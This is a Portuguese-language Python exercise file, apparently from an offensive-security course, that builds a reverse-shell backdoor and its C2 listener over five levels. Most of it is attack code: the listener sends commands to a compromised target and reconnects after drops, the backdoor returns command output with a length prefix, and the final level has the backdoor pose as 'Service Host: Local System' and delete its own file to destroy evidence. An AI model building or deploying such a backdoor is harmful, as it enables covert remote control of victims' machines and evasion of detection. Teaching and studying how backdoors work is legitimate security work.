#%% V1
"""
Nível 1: Feedback Visual (Melhoria do UX)

O Problema: Quando o Listener envia o comando dir, ele fica parado até o Backdoor responder.
O aluno não sabe se o comando foi enviado ou se a conexão caiu.
A Missão: Faça o Listener dar um feedback imediato. Logo após o comando ser digitado
e antes de esperar a resposta do alvo:

Imprima: [*] Enviando comando para o alvo...
Quando a resposta for recebida (e antes de imprimir o resultado),
imprima: [+] Resposta recebida (X bytes). Objetivo: Melhorar a experiência do operador e
diagnosticar problemas de conexão mais rapidamente.
"""


# ... dentro da classe Listener ...

def execute_remotely(self, command):
    if command == 'quit':
        # ... (código de saída) ...
        exit()

    print("[*] Enviando comando para o alvo...")  # FEEDBACK ANTES
    self.connection.send(command.encode())

    full_response = b""
    start_time = time.time()  # Para calcular a latência

    while True:
        data = self.connection.recv(1024)
        full_response += data
        if b'[SEP]' in data:
            break

    end_time = time.time()

    # 1. Parsing da Resposta
    delimiter = b'[SEP]'
    result, new_dir = full_response.split(delimiter, 1)

    # 2. FEEDBACK DE RESPOSTA
    print(f"[+] Resposta recebida ({len(full_response)} bytes) em {end_time - start_time:.2f}s.")
    print("-" * 50)
    print(result.decode('latin-1', errors='ignore'))
    print("-" * 50)

    return new_dir.decode()


# ... (O restante da classe Listener permanece o mesmo) ...



#%% V2

"""
Nível 2: O Comando "Limpar Tela" (Estética)

O Problema: A interface do Listener fica cheia de comandos e outputs bagunçados rapidamente. 
A Missão: Implemente um comando interno no Listener chamado clear ou cls. Se o usuário digitar clear,
o Listener deve limpar a tela do atacante usando os.system('clear') (Linux/Mac) ou os.system('cls') (Windows). 
Nota: Esse comando não deve ser enviado para o Backdoor; ele é um comando interno do Listener.
"""
import socket
import os  # Importar para usar os.system


class Listener:
    # ... (código __init__ e execute_remotely) ...

    def run(self):
        # ... (código para receber diretório inicial) ...
        current_dir = initial_dir

        while True:
            try:
                command = input(f"CyPyShell@{current_dir}> ")

                # TRATAMENTO DO COMANDO INTERNO
                if command.lower() in ['clear', 'cls']:
                    # Limpa a tela (funciona em Linux/Mac/Windows)
                    os.system('cls' if os.name == 'nt' else 'clear')
                    continue  # Volta para o topo do loop sem enviar nada

                if command == 'quit':
                    self.connection.send(command.encode())
                    self.connection.close()
                    break

                new_dir = self.execute_remotely(command)
                current_dir = new_dir

            except Exception as e:
                # ... (código de erro) ...
                break



#%% V3
"""
Nível 3: Robustez de Conexão (Persistência Avançada)

O Problema: Se o Listener for derrubado (CTRL+C), o Backdoor tenta reconectar, mas o 
Listener precisa ser reiniciado manualmente. A Missão: Modifique a classe Listener para que, após 
a conexão cair (ConnectionResetError na função run), ela volte para o estado listener.listen(0) e 
aceite uma nova conexão sem ter que reiniciar o script. Objetivo: Simular um ambiente onde o atacante precisa 
reiniciar o servidor C2 sem perder o Backdoor no alvo.
"""

import socket
import time


class Listener:
    def __init__(self, ip, port):
        self.ip = ip
        self.port = port
        self.listener = self._create_listener()
        self.connection = None  # Inicialmente nulo

    def _create_listener(self):
        # Cria e configura o socket para ouvir
        listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        listener.bind((self.ip, self.port))
        listener.listen(0)
        return listener

    def accept_connection(self):
        # Lógica para esperar e aceitar uma nova conexão
        print(f"[*] Aguardando nova conexão em {self.ip}:{self.port}...")
        self.connection, address = self.listener.accept()
        print(f"[+] Conexão Estabelecida com {address[0]}!")
        return True

    def run(self):
        # Loop principal para manter o Listener vivo
        while True:
            try:
                # 1. Tenta aceitar ou re-aceitar a conexão
                if not self.connection:
                    self.accept_connection()

                # 2. Inicia o loop de comando (como na Fase 2/3)
                initial_payload = self.connection.recv(1024)
                current_dir = initial_payload.decode('latin-1', errors='ignore')

                while True:
                    # ... (O loop de comandos input/execute_remotely vai aqui) ...
                    command = input(f"CyPyShell@{current_dir}> ")

                    if command == 'quit':
                        self.connection.send(command.encode())
                        self.connection.close()
                        self.connection = None  # Prepara para aceitar a próxima
                        break  # Volta para o while principal (aceitar nova conexão)

                    # ... (Lógica de execução e parsing continua) ...
                    new_dir = self.execute_remotely(command)
                    current_dir = new_dir

            except ConnectionResetError:
                print("\n[-] Conexão perdida. Voltando a ouvir...")
                self.connection.close()
                self.connection = None  # Força a aceitar uma nova conexão no próximo loop
            except Exception as e:
                print(f"[-] Erro fatal no Listener: {e}")
                break


#%% V4
"""
Nível 4: Mensagens Longas (Transferência de Arquivos - Prólogo)

O Problema: O recv(1024) é muito limitado. 
Se o alvo usar ls -R em uma pasta com milhares de arquivos, 
o output será maior que 1024 bytes e cortado pelo Listener. 
A Missão: Modifique o execute_remotely do Listener e o run do Backdoor para 
garantir que a mensagem completa seja enviada e recebida, não importando o tamanho. 
Dica: O Backdoor deve enviar o tamanho total da mensagem antes de enviar os dados brutos.
Ex: Envia "98765" bytes, depois envia os 98765 bytes.
"""


# ... dentro da classe Backdoor ...

def run(self):
    if self.connect():
        while True:
            try:
                command = self.connection.recv(1024).decode()
                result = self.execute_command(command)
                current_dir = os.getcwd()

                # 1. PREPARAÇÃO DO PAYLOAD
                delimiter = b'[SEP]'
                full_payload = result + delimiter + current_dir.encode()

                # 2. ENVIANDO O TAMANHO TOTAL
                total_size = str(len(full_payload)).encode()
                # Envia o tamanho, seguido de um delimitador de tamanho (ex: :)
                self.connection.send(total_size + b':')

                # 3. ENVIANDO OS DADOS REAIS
                self.connection.sendall(full_payload)  # sendall garante que TUDO seja enviado

            # ... (código de tratamento de erro) ...
            except ConnectionResetError:
                self.connect()
            except Exception:
                break
        self.connection.close()


# ... dentro da classe Listener ...

    def execute_remotely(self, command):
        # ... (código de envio e verificação de quit) ...
        self.connection.send(command.encode())

        # 1. RECEBENDO O TAMANHO DA RESPOSTA
        size_buffer = b""
        while b':' not in size_buffer:
            size_buffer += self.connection.recv(1)  # Lê byte por byte até achar o ':'

        # Pega o tamanho total do payload (e remove o ':' final)
        total_size = int(size_buffer.split(b':')[0].decode())

        # 2. RECEBENDO OS DADOS DE ACORDO COM O TAMANHO ANUNCIADO
        full_response = b""
        bytes_received = 0

        while bytes_received < total_size:
            # Recebe o restante do pacote (limitado a 4096 bytes por vez)
            chunk = self.connection.recv(total_size - bytes_received)
            full_response += chunk
            bytes_received += len(chunk)

        # 3. Parsing e retorno (o restante do código permanece igual)
        delimiter = b'[SEP]'
        result, new_dir = full_response.split(delimiter, 1)

        # ... (código de impressão e retorno) ...
        print(f"[+] Resposta recebida ({len(full_response)} bytes)...")
        print(result.decode('latin-1', errors='ignore'))
        return new_dir.decode()

#%% V5
"""
Nível 5: Dissimulação (O Engodo)

O Problema: Um processo Python rodando indefinidamente é suspeito. A Missão: Modifique o código do Backdoor para:

Renomear a janela do console para um nome legítimo (Ex: "Service Host" ou "svchost.exe") 
(apenas Windows via os.system("title ...")).

Adicionar um try/except robusto na função run que, em caso de falha crítica, não apenas fecha,
mas envia uma última mensagem de erro ao Listener (se a conexão estiver viva) e depois 
tenta se apagar do disco (os.remove(__file__)) para destruir as evidências.
"""
import socket
import time
import subprocess
import os


class Backdoor:
    def __init__(self, ip, port):
        # 1. DISSIMULAÇÃO: Renomear a janela (Windows)
        if os.name == 'nt':
            os.system('title Service Host: Local System')

        self.connection = None
        self.ip = ip
        self.port = port

    # ... (métodos connect() e execute_command() permanecem iguais) ...

    def run(self):
        if self.connect():
            # ... (código do loop while True de comandos) ...
            while True:
                try:
                    # ... (lógica de recebimento/execução de comando) ...
                    pass
                except ConnectionResetError:
                    self.connect()
                except Exception as e:
                    # 2. AUTO-DESTRUIÇÃO EM CASO DE ERRO FATAL
                    print(f"[-] Erro fatal. Tentando auto-destruição: {e}")
                    try:
                        # Envia uma última mensagem de erro antes de morrer
                        self.connection.send(f"FATAL ERROR: {e}".encode())
                        self.connection.close()
                    except:
                        pass  # Não podemos confiar que a conexão está viva

                    # Apaga o próprio arquivo (apaga 'backdoor_fase3.py')
                    os.remove(__file__)
                    exit()
            self.connection.close()
        # Se falhar no connect inicial, também se destrói
        else:
            os.remove(__file__)























